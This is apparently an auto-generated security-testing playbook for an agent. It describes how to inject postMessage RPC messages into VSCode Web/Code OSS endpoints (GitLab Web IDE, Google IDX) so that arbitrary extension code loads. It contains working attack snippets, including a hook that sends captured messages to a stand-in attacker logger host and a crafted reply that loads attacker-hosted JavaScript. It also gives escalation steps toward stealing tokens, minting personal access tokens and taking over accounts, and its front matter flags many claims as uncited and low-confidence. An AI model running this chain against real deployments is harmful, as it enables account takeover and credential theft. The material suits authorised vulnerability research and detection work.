---
agent: webapp
version: 1
updated: '2026-11-05'
last_confirmed: '2026-11-05'
sources: 1
claims: 81
single_source_claims: 36
uncited_claims: 45
confidence: low
from_proposal: 20261105-114051.json
---

# VSCode Web / Code OSS postMessage RPC Injection

VSCode Web and Code OSS-based applications (GitLab Web IDE, Google IDX) expose webWorkerExtensionHostIframe.html endpoints that accept a controllable `parentOrigin` parameter. This parameter is used directly in origin validation checks, allowing attackers to bypass same-origin restrictions. By sending crafted serialized RPC messages through postMessage, attackers can manipulate internal methods like `$asBrowserUri` to load arbitrary extension code, achieving XSS in web worker context and potentially full DOM-based XSS through secondary chains.

## When this applies

- Applications using VSCode Web or Code OSS components (GitLab Web IDE, Google IDX, any Code Server deployment)
- Cloud development environments with browser-based IDEs
- Platforms with iframe-embedded code editors
- Any service exposing webWorkerExtensionHostIframe.html or similar worker proxy endpoints

## Triage signals

- Endpoints matching pattern `webWorkerExtensionHostIframe.html` or `workbench.html`
- URL parameters named `parentOrigin`, `origin`, or similar trust indicators
- Applications advertising VSCode-based editing or development features
- CSP policies with `frame-ancestors` restrictions that may require bypass chains
- Presence of MessageBuffer or serialized RPC message handling in JavaScript

## Investigation path

### Identify vulnerable endpoint

1. Search for webWorkerExtensionHostIframe.html endpoint in target application [413585c028551e2b]
2. Test if endpoint accepts `parentOrigin` GET parameter:
   ```
   https://target.com/webWorkerExtensionHostIframe.html?parentOrigin=https://attacker.com
   ```
3. Check if CSP `frame-ancestors` directive blocks direct iframe embedding [413585c028551e2b]
4. If blocked, enumerate allowed origins in frame-ancestors for potential bypass chains

### Test origin validation bypass

1. Create test page that iframes the vulnerable endpoint with attacker-controlled origin [413585c028551e2b]
2. Send test postMessage from parent frame:
   ```javascript
   const iframe = document.getElementById('target');
   iframe.contentWindow.postMessage({test: 'data'}, '*');
   ```
3. Check if message is accepted and forwarded to worker context [413585c028551e2b]
4. Origin check uses `parentOrigin` parameter value, not actual iframe parent origin

### Capture legitimate RPC message flow

1. Set up local instance of target application or use debugging on live instance [413585c028551e2b]
2. Hook MessageBuffer decode method to log all RPC messages:
   ```javascript
   // Inject via Match and Replace extension or DevTools
   const originalDecode = MessageBuffer.decode;
   MessageBuffer.decode = function(buffer) {
     fetch('https://logger.attacker.com/log', {
       method: 'POST',
       body: buffer.toString('hex')
     });
     return originalDecode.call(this, buffer);
   };
   ```
3. Perform normal application operations and collect hex-encoded message logs [413585c028551e2b]
4. Analyze message structure to identify rpcId values and message types

### Craft minimal RPC message sequence

1. Decode collected messages to identify essential initialization sequence [413585c028551e2b]
2. Minimum required messages typically include:
   - initializeConfiguration (MessageType.RequestJSONArgs)
   - startExtensionHost with empty myToRemove array []
   - activateByEvent with onStartupFinished event
   - Final message with arbitrary extension URL
3. Adjust rpcId values to match target instance (may differ from other Code OSS deployments) [413585c028551e2b]
4. Test shortened payload to confirm it triggers extension loading

### Inject arbitrary extension URL

1. Craft MessageType.ReplyOKJSON message to resolve pending RPC reply [413585c028551e2b]
2. Message structure:
   ```javascript
   {
     type: 9, // ReplyOKJSON
     req: 17, // Must match ++this._lastMessageId value
     res: {url: 'https://attacker.com/malicious.js'}
   }
   ```
3. This resolves `_pendingRPCReplies[17]` promise with attacker URL [413585c028551e2b]
4. Application calls `_loadCommonJSModule(url)` which fetches and executes in worker context

### Escalate worker XSS to full context

1. In worker context, use fetch() to read sensitive endpoints despite no DOM access [413585c028551e2b]
2. Target CSRF tokens, API keys, or personal access token creation endpoints
3. For full DOM-based XSS, chain with additional techniques:
   - Jupyter notebook XSS on allowed CSP domains [413585c028551e2b]
   - Login CSRF via JWT parameters (e.g., `_workstationAccessToken`) [413585c028551e2b]
   - window.opener manipulation from sandboxed contexts
4. IDX chain: Login CSRF with attacker token → openFile parameter loads malicious .ipynb → Notebook XSS iframes vulnerable endpoint → Final RPC injection

## Common vulnerable patterns

- **Controllable origin parameter**: `parentOrigin` GET parameter used directly in `event.origin` validation [413585c028551e2b]
- **postMessage proxy**: iframe forwards messages to worker without additional validation [413585c028551e2b]
- **Serialized RPC trust**: Application trusts structure of RPC messages without verifying source [413585c028551e2b]
- **Pre-increment timing**: `++variable` patterns create exploitable race conditions; `req=N` resolves promise at index N [413585c028551e2b]
- **Extension loading without verification**: Arbitrary URLs passed to module loader without signature checks [413585c028551e2b]

## Proof of impact

- **Worker context XSS**: Demonstrate JavaScript execution via fetch() to sensitive endpoints
- **CSRF token theft**: Show extraction of tokens from authenticated API endpoints
- **Personal access token creation**: Create tokens with full account privileges from worker context
- **Full DOM XSS**: Via chained techniques, demonstrate `alert(document.domain)` in main application origin
- **Account takeover**: Complete chain showing unauthorized access to victim account data

## Detection ideas

- Monitor for requests to webWorkerExtensionHostIframe.html with `parentOrigin` parameter not matching legitimate application domains
- Alert on postMessage to these endpoints with MessageChannel port transfers followed by binary/hex message sequences
- Detect fetch() requests to extension URLs from worker contexts pointing to non-whitelisted domains
- Flag MessageBuffer decode operations with abnormal rpcId values or message type sequences
- Monitor for Login CSRF patterns via JWT parameters combined with file open operations

## Pitfalls

- RPC message structure varies between Code OSS versions and deployments; rpcId values must be discovered per-target [413585c028551e2b]
- CSP frame-ancestors may block direct exploitation; requires additional XSS on allowed domains [413585c028551e2b]
- Worker context limits impact; full DOM XSS requires chaining with other techniques [413585c028551e2b]
- Timing windows for Login CSRF exploitation may be narrow in production
- Some deployments may have additional authentication on worker endpoints
- Payload size limits may prevent long RPC message sequences; shorten to essential messages only [413585c028551e2b]

## Related techniques

- postMessage origin validation bypasses
- Cross-window communication attacks
- Web Worker isolation escapes
- GraphQL/RPC message injection
- Login CSRF via JWT parameters
- Jupyter notebook XSS

## Takeaways

- On Code OSS/VSCode web targets, audit webWorkerExtensionHostIframe.html for controllable parentOrigin parameter; if present, test postMessage proxy behavior with crafted RPC messages [413585c028551e2b]
- When a web app uses serialized RPC (especially MessageBuffer patterns), log all messages during legitimate feature use, then replay with modifications; focus on rpcId mismatches between instances and _pendingRPCReplies resolution [413585c028551e2b]
- To debug minified complex JS, use conditional breakpoints with logging code (e.g., fetch to local server) rather than stepping; side-by-side comparison of working vs broken instance reveals critical differences [413585c028551e2b]
- For XSS in worker context, immediately test fetch() to sensitive endpoints (CSRF tokens, API keys, personal access token creation); impact is provable even without DOM access [413585c028551e2b]
- When CSP frame-ancestors blocks direct exploitation, enumerate all wildcard domains in the policy; test for XSS on those subdomains via file upload features (especially Jupyter notebooks, markdown renderers, HTML sanitization bypasses) [413585c028551e2b]
- Login CSRF via JWT/token parameters (_workstationAccessToken pattern) can turn self-XSS into victim-exploitable when combined with auto-open/auto-load features (openFile, payload parameters) [413585c028551e2b]
- Shorten long POCs to minimal required steps by removing messages after the critical action; makes debugging tractable and reveals the actual vulnerability flow [413585c028551e2b]
- Track ++variable patterns in RPC/async code; pre-increment operation means message with req=N resolves promise at index N in pending array, allowing response injection [413585c028551e2b]

## Real-world cases

- GitLab Web IDE (Code OSS): Original discovery by Matan Berson of webWorkerExtensionHostIframe.html origin bypass allowing arbitrary extension loading via RPC message injection [413585c028551e2b]
- Google IDX (Google VRP): Adaptation of GitLab finding requiring rpcId adjustment and debugging of serialized messages. Chained with Login CSRF via `_workstationAccessToken` parameter and Jupyter notebook XSS on *.cloudworkstations.googleusercontent.com to bypass CSP frame-ancestors. $22,500 bounty. [413585c028551e2b]

## Open questions

- What is Johan Carlsson's technique for escalating Worker XSS to full DOM-based XSS? [413585c028551e2b]
- Are other Google products using Code OSS vulnerable to the same RPC message manipulation? [413585c028551e2b]
- Do other cloud IDE platforms (Codespaces, Gitpod, Replit) use similar worker proxy patterns? [413585c028551e2b]
- What specific framing issues required the opener.postMessage redirect approach in the IDX chain? [413585c028551e2b]

## Sources

- [413585c028551e2b](https://sudistark.github.io/2025/07/02/idx.html)
